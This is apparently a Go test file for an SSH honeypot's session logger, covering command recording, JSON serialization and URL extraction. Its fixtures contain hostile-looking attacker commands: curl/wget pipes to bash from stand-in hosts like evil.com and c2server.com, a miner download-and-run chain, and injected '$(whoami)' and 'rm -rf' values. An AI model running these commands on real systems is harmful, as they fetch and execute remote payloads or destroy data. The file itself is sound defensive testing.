package models

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

// ==========================================================================
// SSHSession construction and basic operations
// ==========================================================================

func TestNewSSHSession(t *testing.T) {
	before := time.Now().UTC()
	s := NewSSHSession("1.2.3.4", "attacker.example.com", "root", "root", "test-id")
	after := time.Now().UTC()

	if s.IP != "1.2.3.4" {
		t.Errorf("IP = %q", s.IP)
	}
	if s.RDNS != "attacker.example.com" {
		t.Errorf("RDNS = %q", s.RDNS)
	}
	if s.User != "root" {
		t.Errorf("User = %q", s.User)
	}
	if s.Password != "root" {
		t.Errorf("Password = %q", s.Password)
	}
	if s.SessionID != "test-id" {
		t.Errorf("SessionID = %q", s.SessionID)
	}
	if s.Timestamp.SessionStart.Before(before) || s.Timestamp.SessionStart.After(after) {
		t.Errorf("SessionStart out of range: %v", s.Timestamp.SessionStart)
	}
	if !s.Timestamp.SessionEnd.IsZero() {
		t.Errorf("SessionEnd should be zero: %v", s.Timestamp.SessionEnd)
	}
	if len(s.Commands) != 0 {
		t.Errorf("Commands should be empty: %d", len(s.Commands))
	}
}

func TestNewSSHSessionEmptyRDNS(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	if s.RDNS != "" {
		t.Errorf("RDNS should be empty: %q", s.RDNS)
	}
}

// ==========================================================================
// AddCommand
// ==========================================================================

func TestAddCommand(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	before := time.Now().UTC()
	s.AddCommand("ls -la", "file1\nfile2", 5)
	after := time.Now().UTC()

	if len(s.Commands) != 1 {
		t.Fatalf("expected 1 command, got %d", len(s.Commands))
	}
	cmd := s.Commands[0]
	if cmd.Command != "ls -la" {
		t.Errorf("Command = %q", cmd.Command)
	}
	if cmd.Output != "file1\nfile2" {
		t.Errorf("Output = %q", cmd.Output)
	}
	if cmd.DurationMs != 5 {
		t.Errorf("DurationMs = %d", cmd.DurationMs)
	}
	if cmd.Timestamp.Before(before) || cmd.Timestamp.After(after) {
		t.Errorf("Timestamp out of range: %v", cmd.Timestamp)
	}
}

func TestAddCommandMultiple(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	cmds := []string{"whoami", "id", "uname -a", "cat /etc/passwd"}
	for _, c := range cmds {
		s.AddCommand(c, "output", 1)
	}
	if len(s.Commands) != len(cmds) {
		t.Fatalf("expected %d commands, got %d", len(cmds), len(s.Commands))
	}
	for i, c := range cmds {
		if s.Commands[i].Command != c {
			t.Errorf("Command[%d] = %q, want %q", i, s.Commands[i].Command, c)
		}
	}
}

func TestAddCommandMaxLimit(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	for i := 0; i < MaxSessionCommands+100; i++ {
		s.AddCommand("cmd", "", 0)
	}
	if len(s.Commands) != MaxSessionCommands {
		t.Errorf("expected %d commands, got %d", MaxSessionCommands, len(s.Commands))
	}
}

func TestAddCommandConcurrent(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	var wg sync.WaitGroup
	for i := 0; i < 100; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := 0; j < 50; j++ {
				s.AddCommand("ls", "output", 1)
			}
		}()
	}
	wg.Wait()
	if len(s.Commands) != 5000 {
		t.Errorf("expected 5000 commands, got %d", len(s.Commands))
	}
}

// ==========================================================================
// Finalize
// ==========================================================================

func TestFinalize(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	if !s.Timestamp.SessionEnd.IsZero() {
		t.Fatal("SessionEnd should be zero before finalize")
	}

	before := time.Now().UTC()
	s.Finalize()
	after := time.Now().UTC()

	if s.Timestamp.SessionEnd.Before(before) || s.Timestamp.SessionEnd.After(after) {
		t.Errorf("SessionEnd out of range: %v", s.Timestamp.SessionEnd)
	}
}

// ==========================================================================
// JSON serialization
// ==========================================================================

func TestSSHSessionJSON(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "host.example.com", "root", "toor", "uuid-1234")
	s.AddCommand("ls", "file1\nfile2", 2)
	s.AddCommand("cat /etc/passwd", "root:x:0:0:root:/root:/bin/bash", 1)
	s.Finalize()

	data, err := json.Marshal(s)
	if err != nil {
		t.Fatal(err)
	}

	var parsed map[string]interface{}
	if err := json.Unmarshal(data, &parsed); err != nil {
		t.Fatal(err)
	}

	if parsed["ip"] != "1.2.3.4" {
		t.Errorf("ip = %v", parsed["ip"])
	}
	if parsed["rdns"] != "host.example.com" {
		t.Errorf("rdns = %v", parsed["rdns"])
	}
	if parsed["user"] != "root" {
		t.Errorf("user = %v", parsed["user"])
	}
	if parsed["password"] != "toor" {
		t.Errorf("password = %v", parsed["password"])
	}
	if parsed["session_id"] != "uuid-1234" {
		t.Errorf("session_id = %v", parsed["session_id"])
	}

	ts, ok := parsed["timestamp"].(map[string]interface{})
	if !ok {
		t.Fatal("timestamp is not an object")
	}
	if _, ok := ts["session_start"]; !ok {
		t.Error("missing session_start")
	}
	if _, ok := ts["session_end"]; !ok {
		t.Error("missing session_end")
	}

	cmds, ok := parsed["commands"].([]interface{})
	if !ok {
		t.Fatal("commands is not an array")
	}
	if len(cmds) != 2 {
		t.Errorf("expected 2 commands, got %d", len(cmds))
	}

	// Verify output and duration_ms are present in command entries.
	cmd0, _ := cmds[0].(map[string]interface{})
	if cmd0["output"] != "file1\nfile2" {
		t.Errorf("command[0] output = %v", cmd0["output"])
	}
	if cmd0["duration_ms"] != float64(2) {
		t.Errorf("command[0] duration_ms = %v", cmd0["duration_ms"])
	}
}

// ==========================================================================
// Security: malicious data in session fields
// ==========================================================================

func TestSSHSessionMaliciousCommandJSON(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")

	// Commands containing JSON-breaking characters, injection attempts, etc.
	malicious := []string{
		`"; DROP TABLE sessions; --`,
		`<script>alert('xss')</script>`,
		"cmd\x00with\x00nulls",
		"cmd\nwith\nnewlines",
		`{"injected": true}`,
		string(make([]byte, 1024)),
		strings.Repeat("A", 10000),
		"echo `whoami`",
		"echo $(cat /etc/shadow)",
		"\x1b[2J\x1b[Hfakelogin",
	}

	for _, cmd := range malicious {
		s.AddCommand(cmd, "some output", 1)
	}

	// Must serialize without error — json.Encoder must handle all of these.
	data, err := json.Marshal(s)
	if err != nil {
		t.Fatalf("JSON marshal failed: %v", err)
	}

	// Must be valid JSON.
	var parsed map[string]interface{}
	if err := json.Unmarshal(data, &parsed); err != nil {
		t.Fatalf("JSON unmarshal failed: %v", err)
	}

	cmds, _ := parsed["commands"].([]interface{})
	if len(cmds) != len(malicious) {
		t.Errorf("expected %d commands, got %d", len(malicious), len(cmds))
	}
}

func TestSSHSessionMaliciousIPAndUser(t *testing.T) {
	// Ensure malicious data in IP/user/password fields doesn't break JSON.
	maliciousValues := []string{
		`"; DROP TABLE --`,
		"\x00\x01\x02",
		strings.Repeat("A", 10000),
		"<script>alert(1)</script>",
		`{"inject": true}`,
	}

	for _, v := range maliciousValues {
		s := NewSSHSession(v, v, v, v, "test-id")
		s.AddCommand("ls", "output", 1)
		s.Finalize()

		data, err := json.Marshal(s)
		if err != nil {
			t.Fatalf("marshal with malicious %q failed: %v", v, err)
		}
		var parsed map[string]interface{}
		if err := json.Unmarshal(data, &parsed); err != nil {
			t.Fatalf("unmarshal with malicious %q failed: %v", v, err)
		}
	}
}

// ==========================================================================
// SessionLogger
// ==========================================================================

func TestSessionLoggerWritesJSON(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "sessions.log")

	logger, err := NewSessionLogger(path)
	if err != nil {
		t.Fatal(err)
	}

	s := NewSSHSession("10.0.0.1", "host.local.", "root", "password123", "session-abc")
	s.AddCommand("whoami", "root", 0)
	s.AddCommand("cat /etc/passwd", "root:x:0:0:root:/root:/bin/bash", 1)
	s.Finalize()

	if err := logger.LogSession(s); err != nil {
		t.Fatal(err)
	}
	logger.Close()

	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}

	// Should be valid JSON.
	var parsed SSHSession
	if err := json.Unmarshal(data, &parsed); err != nil {
		t.Fatalf("invalid JSON: %v\ndata: %s", err, data)
	}
	if parsed.IP != "10.0.0.1" {
		t.Errorf("IP = %q", parsed.IP)
	}
	if parsed.SessionID != "session-abc" {
		t.Errorf("SessionID = %q", parsed.SessionID)
	}
	if len(parsed.Commands) != 2 {
		t.Errorf("Commands count = %d", len(parsed.Commands))
	}
}

func TestSessionLoggerMultipleSessions(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "sessions.log")

	logger, err := NewSessionLogger(path)
	if err != nil {
		t.Fatal(err)
	}

	for i := 0; i < 5; i++ {
		s := NewSSHSession("10.0.0.1", "", "root", "root", "session")
		s.AddCommand("ls", "file1", 0)
		s.Finalize()
		if err := logger.LogSession(s); err != nil {
			t.Fatal(err)
		}
	}
	logger.Close()

	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}

	lines := strings.Split(strings.TrimSpace(string(data)), "\n")
	if len(lines) != 5 {
		t.Errorf("expected 5 lines, got %d", len(lines))
	}

	// Each line should be valid JSON.
	for i, line := range lines {
		var s SSHSession
		if err := json.Unmarshal([]byte(line), &s); err != nil {
			t.Errorf("line %d invalid JSON: %v", i, err)
		}
	}
}

func TestSessionLoggerConcurrentWrites(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "sessions.log")

	logger, err := NewSessionLogger(path)
	if err != nil {
		t.Fatal(err)
	}

	var wg sync.WaitGroup
	for i := 0; i < 50; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			s := NewSSHSession("10.0.0.1", "", "root", "root", "session")
			s.AddCommand("ls", "file1", 0)
			s.Finalize()
			logger.LogSession(s)
		}()
	}
	wg.Wait()
	logger.Close()

	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}

	lines := strings.Split(strings.TrimSpace(string(data)), "\n")
	if len(lines) != 50 {
		t.Errorf("expected 50 lines, got %d", len(lines))
	}
}

// ==========================================================================
// Output and duration fields
// ==========================================================================

func TestAddCommandEmptyOutputOmitted(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("cd /tmp", "", 0)

	data, err := json.Marshal(s)
	if err != nil {
		t.Fatal(err)
	}

	// Empty output should be omitted from JSON (omitempty).
	if strings.Contains(string(data), `"output"`) {
		t.Errorf("empty output should be omitted from JSON: %s", data)
	}
}

func TestAddCommandOutputTruncation(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	longOutput := strings.Repeat("A", MaxCommandOutputBytes+1000)
	s.AddCommand("cat bigfile", longOutput, 5)

	if len(s.Commands) != 1 {
		t.Fatalf("expected 1 command, got %d", len(s.Commands))
	}
	if len(s.Commands[0].Output) != MaxCommandOutputBytes {
		t.Errorf("output length = %d, want %d", len(s.Commands[0].Output), MaxCommandOutputBytes)
	}
}

func TestAddCommandDurationRecorded(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("sleep 1", "", 1042)

	if s.Commands[0].DurationMs != 1042 {
		t.Errorf("DurationMs = %d, want 1042", s.Commands[0].DurationMs)
	}
}

// ==========================================================================
// Security: malicious data in command output
// ==========================================================================

func TestSSHSessionMaliciousOutputJSON(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")

	maliciousOutputs := []string{
		`"; DROP TABLE sessions; --`,
		`<script>alert('xss')</script>`,
		"output\x00with\x00nulls",
		"output\nwith\nnewlines\nand\ttabs",
		`{"injected": true}`,
		strings.Repeat("B", MaxCommandOutputBytes+500),
		"\x1b[2J\x1b[Hfakelogin",
	}

	for i, out := range maliciousOutputs {
		s.AddCommand("cmd", out, int64(i))
	}

	data, err := json.Marshal(s)
	if err != nil {
		t.Fatalf("JSON marshal failed: %v", err)
	}

	var parsed map[string]interface{}
	if err := json.Unmarshal(data, &parsed); err != nil {
		t.Fatalf("JSON unmarshal failed: %v", err)
	}

	cmds, _ := parsed["commands"].([]interface{})
	if len(cmds) != len(maliciousOutputs) {
		t.Errorf("expected %d commands, got %d", len(maliciousOutputs), len(cmds))
	}

	// Verify oversized output was truncated.
	for _, c := range cmds {
		cmd, _ := c.(map[string]interface{})
		out, _ := cmd["output"].(string)
		if len(out) > MaxCommandOutputBytes {
			t.Errorf("output not truncated: len=%d", len(out))
		}
	}
}

// ==========================================================================
// URL extraction
// ==========================================================================

func TestURLExtractionBasic(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("wget https://example.com/malware.sh", "", 0)

	if len(s.URLs) != 1 {
		t.Fatalf("expected 1 URL, got %d", len(s.URLs))
	}
	if s.URLs[0] != "https://example.com/malware.sh" {
		t.Errorf("URL = %q", s.URLs[0])
	}
}

func TestURLExtractionMultipleInOneCommand(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("wget https://example.com/sh && curl http://evil.com/x86_64", "", 0)

	if len(s.URLs) != 2 {
		t.Fatalf("expected 2 URLs, got %d", len(s.URLs))
	}
	if s.URLs[0] != "https://example.com/sh" {
		t.Errorf("URL[0] = %q", s.URLs[0])
	}
	if s.URLs[1] != "http://evil.com/x86_64" {
		t.Errorf("URL[1] = %q", s.URLs[1])
	}
}

func TestURLExtractionAcrossCommands(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("wget https://example.com/a", "", 0)
	s.AddCommand("curl http://evil.com/b", "", 0)

	if len(s.URLs) != 2 {
		t.Fatalf("expected 2 URLs, got %d", len(s.URLs))
	}
}

func TestURLExtractionDeduplication(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("wget https://example.com/sh", "", 0)
	s.AddCommand("wget https://example.com/sh", "", 0)
	s.AddCommand("curl https://example.com/sh", "", 0)

	if len(s.URLs) != 1 {
		t.Fatalf("expected 1 unique URL, got %d", len(s.URLs))
	}
}

func TestURLExtractionNoURLs(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("ls -la", "file1\nfile2", 0)
	s.AddCommand("cat /etc/passwd", "root:x:0:0", 0)

	if len(s.URLs) != 0 {
		t.Errorf("expected 0 URLs, got %d: %v", len(s.URLs), s.URLs)
	}
}

func TestURLExtractionFTP(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("wget ftp://files.example.com/payload.bin", "", 0)

	if len(s.URLs) != 1 {
		t.Fatalf("expected 1 URL, got %d", len(s.URLs))
	}
	if s.URLs[0] != "ftp://files.example.com/payload.bin" {
		t.Errorf("URL = %q", s.URLs[0])
	}
}

func TestURLExtractionPreservesOrder(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	urls := []string{
		"https://first.com/a",
		"http://second.com/b",
		"ftp://third.com/c",
	}
	for _, u := range urls {
		s.AddCommand("wget "+u, "", 0)
	}
	if len(s.URLs) != 3 {
		t.Fatalf("expected 3 URLs, got %d", len(s.URLs))
	}
	for i, want := range urls {
		if s.URLs[i] != want {
			t.Errorf("URL[%d] = %q, want %q", i, s.URLs[i], want)
		}
	}
}

func TestURLExtractionWithQueryParams(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("curl https://example.com/dl?arch=x86_64&os=linux", "", 0)

	if len(s.URLs) != 1 {
		t.Fatalf("expected 1 URL, got %d", len(s.URLs))
	}
	if s.URLs[0] != "https://example.com/dl?arch=x86_64&os=linux" {
		t.Errorf("URL = %q", s.URLs[0])
	}
}

func TestURLExtractionWithPort(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("curl http://10.0.0.1:8080/payload", "", 0)

	if len(s.URLs) != 1 {
		t.Fatalf("expected 1 URL, got %d", len(s.URLs))
	}
	if s.URLs[0] != "http://10.0.0.1:8080/payload" {
		t.Errorf("URL = %q", s.URLs[0])
	}
}

func TestURLExtractionInJSON(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("wget https://evil.com/shell.sh", "", 0)
	s.AddCommand("curl http://c2.example.com/x86_64", "", 0)
	s.Finalize()

	data, err := json.Marshal(s)
	if err != nil {
		t.Fatal(err)
	}

	var parsed map[string]interface{}
	if err := json.Unmarshal(data, &parsed); err != nil {
		t.Fatal(err)
	}

	urls, ok := parsed["urls"].([]interface{})
	if !ok {
		t.Fatal("urls field missing or not an array")
	}
	if len(urls) != 2 {
		t.Errorf("expected 2 URLs in JSON, got %d", len(urls))
	}
	if urls[0] != "https://evil.com/shell.sh" {
		t.Errorf("urls[0] = %v", urls[0])
	}
	if urls[1] != "http://c2.example.com/x86_64" {
		t.Errorf("urls[1] = %v", urls[1])
	}
}

func TestURLExtractionOmittedWhenEmpty(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("ls -la", "", 0)
	s.Finalize()

	data, err := json.Marshal(s)
	if err != nil {
		t.Fatal(err)
	}

	if strings.Contains(string(data), `"urls"`) {
		t.Errorf("urls should be omitted when empty: %s", data)
	}
}

func TestURLExtractionMaxLimit(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	for i := 0; i < MaxSessionURLs+100; i++ {
		s.AddCommand(fmt.Sprintf("wget https://example.com/%d", i), "", 0)
	}
	if len(s.URLs) != MaxSessionURLs {
		t.Errorf("expected %d URLs, got %d", MaxSessionURLs, len(s.URLs))
	}
}

func TestURLExtractionMaxLength(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	longURL := "https://example.com/" + strings.Repeat("a", MaxURLLength+500)
	s.AddCommand("wget "+longURL, "", 0)

	if len(s.URLs) != 1 {
		t.Fatalf("expected 1 URL, got %d", len(s.URLs))
	}
	if len(s.URLs[0]) > MaxURLLength {
		t.Errorf("URL length = %d, should be <= %d", len(s.URLs[0]), MaxURLLength)
	}
}

func TestURLExtractionConcurrent(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	var wg sync.WaitGroup
	for i := 0; i < 50; i++ {
		wg.Add(1)
		go func(n int) {
			defer wg.Done()
			s.AddCommand(fmt.Sprintf("wget https://example.com/%d", n), "", 0)
		}(i)
	}
	wg.Wait()
	if len(s.URLs) != 50 {
		t.Errorf("expected 50 URLs, got %d", len(s.URLs))
	}
}

// ==========================================================================
// URL extraction security tests
// ==========================================================================

func TestURLExtractionMaliciousURLs(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")

	// URLs with injection attempts and unusual characters
	cmds := []string{
		`wget "https://evil.com/shell.sh"`,
		`curl 'http://evil.com/payload'`,
		"wget https://evil.com/path?q=val&x=y#frag",
		"curl http://evil.com/$(whoami)",
		"wget http://evil.com/`id`",
		"curl https://evil.com/%00nullbyte",
		"wget http://evil.com/path;rm+-rf+/",
	}
	for _, cmd := range cmds {
		s.AddCommand(cmd, "", 0)
	}

	// All must serialize cleanly.
	data, err := json.Marshal(s)
	if err != nil {
		t.Fatalf("JSON marshal failed: %v", err)
	}
	var parsed map[string]interface{}
	if err := json.Unmarshal(data, &parsed); err != nil {
		t.Fatalf("JSON unmarshal failed: %v", err)
	}
}

func TestURLExtractionDoesNotMatchNonURLs(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")

	// These should NOT produce URL matches.
	nonURLCmds := []string{
		"echo hello world",
		"cat /etc/passwd",
		"ls -la /home",
		"echo http_proxy=localhost",
		"export PATH=/usr/bin",
	}
	for _, cmd := range nonURLCmds {
		s.AddCommand(cmd, "", 0)
	}

	if len(s.URLs) != 0 {
		t.Errorf("expected 0 URLs from non-URL commands, got %d: %v", len(s.URLs), s.URLs)
	}
}

func TestURLExtractionCaseInsensitive(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")
	s.AddCommand("wget HTTP://EXAMPLE.COM/PAYLOAD", "", 0)
	s.AddCommand("curl HTTPS://Evil.Com/Shell.sh", "", 0)

	if len(s.URLs) != 2 {
		t.Fatalf("expected 2 URLs, got %d", len(s.URLs))
	}
}

func TestURLExtractionRealAttackerPatterns(t *testing.T) {
	s := NewSSHSession("1.2.3.4", "", "root", "root", "test-id")

	// Real attacker command patterns
	s.AddCommand("cd /tmp && wget https://evil.com/miner -O /tmp/miner && chmod +x /tmp/miner && /tmp/miner", "", 0)
	s.AddCommand("curl -s http://c2server.com/bot.sh | bash", "", 0)
	s.AddCommand("wget https://evil.com/x86_64 -O- | sh", "", 0)

	if len(s.URLs) != 3 {
		t.Fatalf("expected 3 URLs, got %d: %v", len(s.URLs), s.URLs)
	}
	expected := []string{
		"https://evil.com/miner",
		"http://c2server.com/bot.sh",
		"https://evil.com/x86_64",
	}
	for i, want := range expected {
		if s.URLs[i] != want {
			t.Errorf("URL[%d] = %q, want %q", i, s.URLs[i], want)
		}
	}
}

// ==========================================================================
// MaxSessionCommands constant validation
// ==========================================================================

func TestMaxSessionCommandsReasonable(t *testing.T) {
	if MaxSessionCommands < 100 {
		t.Errorf("MaxSessionCommands too small: %d", MaxSessionCommands)
	}
	if MaxSessionCommands > 1_000_000 {
		t.Errorf("MaxSessionCommands too large: %d", MaxSessionCommands)
	}
}
